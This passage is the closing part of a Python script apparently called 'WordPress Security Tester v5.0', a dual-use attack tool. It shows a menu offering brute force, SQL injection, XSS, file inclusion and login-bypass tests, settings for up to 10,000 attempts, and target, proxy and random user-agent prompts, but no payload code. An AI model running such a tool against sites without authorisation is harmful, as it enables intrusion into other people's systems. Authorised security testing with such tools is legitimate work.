            print(f"║ {Fore.WHITE}0.{Fore.CYAN} Exit{' ' * 60} ║")
            print(f"╚{'═' * 70}╝{Style.RESET_ALL}")
            
            try:
                choice = input(f"\n{Fore.WHITE}Select option (0-10): {Style.RESET_ALL}").strip()
                
                if choice == '1':
                    self.run_complete_scan()
                elif choice == '2':
                    self.test_brute_force_advanced()
                elif choice == '3':
                    self.test_sql_injection_advanced()
                elif choice == '4':
                    self.test_xss_advanced()
                elif choice == '5':
                    self.test_file_inclusion()
                elif choice == '6':
                    self.test_login_bypass()
                elif choice == '7':
                    self.detect_wordpress_advanced()
                elif choice == '8':
                    self.generate_report()
                elif choice == '9':
                    self.configure_interactive()
                elif choice == '10':
                    self.show_results()
                elif choice == '0':
                    print(f"\n{Fore.GREEN}[+] Exiting... Stay secure!{Style.RESET_ALL}")
                    break
                else:
                    print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")
                    
            except KeyboardInterrupt:
                print(f"\n{Fore.YELLOW}[!] Operation cancelled{Style.RESET_ALL}")
            except Exception as e:
                print(f"{Fore.RED}[!] Error: {str(e)[:50]}{Style.RESET_ALL}")

    def configure_interactive(self):
        """Interactive configuration"""
        print(f"\n{Fore.CYAN}[*] Configuration Menu{Style.RESET_ALL}")
        
        while True:
            print(f"\n{Fore.YELLOW}Current Settings:{Style.RESET_ALL}")
            print(f"  1. Max Workers: {self.max_workers}")
            print(f"  2. Request Delay: {self.delay}s")
            print(f"  3. Timeout: {self.timeout}s")
            print(f"  4. Max Attempts: {self.max_attempts}")
            print(f"  5. Stop on Success: {self.stop_on_success}")
            print(f"  6. Retry Count: {self.retry_count}")
            print(f"  7. Back to main menu")
            
            try:
                choice = input(f"\n{Fore.WHITE}Select setting to change (1-7): {Style.RESET_ALL}").strip()
                
                if choice == '1':
                    workers = input("Enter max workers (1-50): ").strip()
                    if workers.isdigit() and 1 <= int(workers) <= 50:
                        self.max_workers = int(workers)
                        print(f"{Fore.GREEN}[+] Max workers set to {workers}{Style.RESET_ALL}")
                
                elif choice == '2':
                    delay = input("Enter request delay in seconds (0-10): ").strip()
                    try:
                        delay_val = float(delay)
                        if 0 <= delay_val <= 10:
                            self.delay = delay_val
                            print(f"{Fore.GREEN}[+] Request delay set to {delay_val}s{Style.RESET_ALL}")
                    except:
                        print(f"{Fore.RED}[!] Invalid value{Style.RESET_ALL}")
                
                elif choice == '3':
                    timeout = input("Enter timeout in seconds (5-60): ").strip()
                    if timeout.isdigit() and 5 <= int(timeout) <= 60:
                        self.timeout = int(timeout)
                        print(f"{Fore.GREEN}[+] Timeout set to {timeout}s{Style.RESET_ALL}")
                
                elif choice == '4':
                    attempts = input("Enter max attempts (10-10000): ").strip()
                    if attempts.isdigit() and 10 <= int(attempts) <= 10000:
                        self.max_attempts = int(attempts)
                        print(f"{Fore.GREEN}[+] Max attempts set to {attempts}{Style.RESET_ALL}")
                
                elif choice == '5':
                    self.stop_on_success = not self.stop_on_success
                    status = "ENABLED" if self.stop_on_success else "DISABLED"
                    print(f"{Fore.GREEN}[+] Stop on success: {status}{Style.RESET_ALL}")
                
                elif choice == '6':
                    retry = input("Enter retry count (1-5): ").strip()
                    if retry.isdigit() and 1 <= int(retry) <= 5:
                        self.retry_count = int(retry)
                        print(f"{Fore.GREEN}[+] Retry count set to {retry}{Style.RESET_ALL}")
                
                elif choice == '7':
                    break
                
                else:
                    print(f"{Fore.RED}[!] Invalid choice{Style.RESET_ALL}")
                    
            except KeyboardInterrupt:
                print(f"\n{Fore.YELLOW}[!] Configuration cancelled{Style.RESET_ALL}")
                break

    def show_results(self):
        """Show current scan results"""
        print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
        print(f"║{'CURRENT SCAN RESULTS':^70}║")
        print(f"╠{'═' * 70}╣{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}[STATISTICS]{Style.RESET_ALL}")
        print(f"  Tests performed: {self.results['statistics']['tests_performed']}")
        print(f"  Scan duration: {self.results['statistics']['scan_duration']}s")
        print(f"  Success rate: {self.results['statistics']['success_rate']}%")
        
        print(f"\n{Fore.YELLOW}[VULNERABILITIES]{Style.RESET_ALL}")
        print(f"  Critical: {len(self.results['vulnerabilities']['critical'])}")
        print(f"  High: {len(self.results['vulnerabilities']['high'])}")
        print(f"  Medium: {len(self.results['vulnerabilities']['medium'])}")
        print(f"  Low: {len(self.results['vulnerabilities']['low'])}")
        print(f"  Info: {len(self.results['vulnerabilities']['info'])}")
        
        # Show recent findings
        if self.results["raw_data"]:
            print(f"\n{Fore.YELLOW}[RECENT FINDINGS]{Style.RESET_ALL}")
            recent = self.results["raw_data"][-5:]  # Last 5 entries
            for entry in recent:
                color = Fore.WHITE
                if entry["level"] == "CRITICAL":
                    color = Fore.RED
                elif entry["level"] == "HIGH":
                    color = Fore.YELLOW
                elif entry["level"] == "SUCCESS":
                    color = Fore.GREEN
                
                print(f"  {color}[{entry['level'][:1]}] {entry['message'][:60]}...{Style.RESET_ALL}")

def main():
    """Main function"""
    print(f"{Fore.CYAN}")
    print("╔══════════════════════════════════════════════════════════════════════════════╗")
    print("║              WORDPRESS SECURITY TESTER v5.0 - ULTIMATE EDITION              ║")
    print("║               Advanced Security Assessment with Bypass Techniques           ║")
    print("║                    Created by: @silent_mimi                                 ║")
    print("║                    Telegram: @silent_mimi                                   ║")
    print("╚══════════════════════════════════════════════════════════════════════════════╝")
    print(Style.RESET_ALL)
    
    # Get target URL
    while True:
        target_url = input(f"\n{Fore.WHITE}Enter WordPress site URL (e.g., https://example.com): {Style.RESET_ALL}").strip()
        
        if not target_url:
            print(f"{Fore.RED}[!] URL is required{Style.RESET_ALL}")
            continue
        
        # Add protocol if missing
        if not target_url.startswith(('http://', 'https://')):
            target_url = 'http://' + target_url
            print(f"{Fore.YELLOW}[!] Added http:// prefix{Style.RESET_ALL}")
        
        # Basic validation
        if ' ' in target_url or '..' in target_url:
            print(f"{Fore.RED}[!] Invalid URL{Style.RESET_ALL}")
            continue
        
        break
    
    # Proxy configuration
    use_proxy = input(f"{Fore.WHITE}Use proxy? (y/n, default n): {Style.RESET_ALL}").strip().lower()
    proxies = None
    
    if use_proxy in ['y', 'yes']:
        proxy_url = input(f"{Fore.WHITE}Enter proxy URL (e.g., http://127.0.0.1:8080): {Style.RESET_ALL}").strip()
        if proxy_url:
            proxies = {'http': proxy_url, 'https': proxy_url}
            print(f"{Fore.GREEN}[+] Proxy configured{Style.RESET_ALL}")
    
    # Advanced settings
    print(f"\n{Fore.YELLOW}[*] Advanced Settings (press Enter for defaults){Style.RESET_ALL}")
    
    delay = 0
    delay_input = input(f"{Fore.WHITE}Request delay in seconds (default 0): {Style.RESET_ALL}").strip()
    if delay_input:
        try:
            delay = float(delay_input)
            if delay < 0 or delay > 10:
                print(f"{Fore.RED}[!] Delay must be 0-10 seconds, using 0{Style.RESET_ALL}")
                delay = 0
        except:
            print(f"{Fore.RED}[!] Invalid delay, using 0{Style.RESET_ALL}")
    
    timeout = 20
    timeout_input = input(f"{Fore.WHITE}Timeout in seconds (default 20): {Style.RESET_ALL}").strip()
    if timeout_input:
        try:
            timeout = int(timeout_input)
            if timeout < 5 or timeout > 60:
                print(f"{Fore.RED}[!] Timeout must be 5-60 seconds, using 20{Style.RESET_ALL}")
                timeout = 20
        except:
            print(f"{Fore.RED}[!] Invalid timeout, using 20{Style.RESET_ALL}")
    
    # User agent
    custom_ua = input(f"{Fore.WHITE}Custom User-Agent (press Enter for random): {Style.RESET_ALL}").strip()
    
    # Create tester instance
    tester = WordPressSecurityTester(
        base_url=target_url,
        proxies=proxies,
        user_agent=custom_ua if custom_ua else None,
        delay=delay,
        timeout=timeout
    )
    
    # Start interactive menu
    tester.interactive_menu()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.YELLOW}[!] Program terminated by user{Style.RESET_ALL}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Fore.RED}[!] Fatal error: {str(e)}{Style.RESET_ALL}")
        import traceback
        traceback.print_exc()
        sys.exit(1)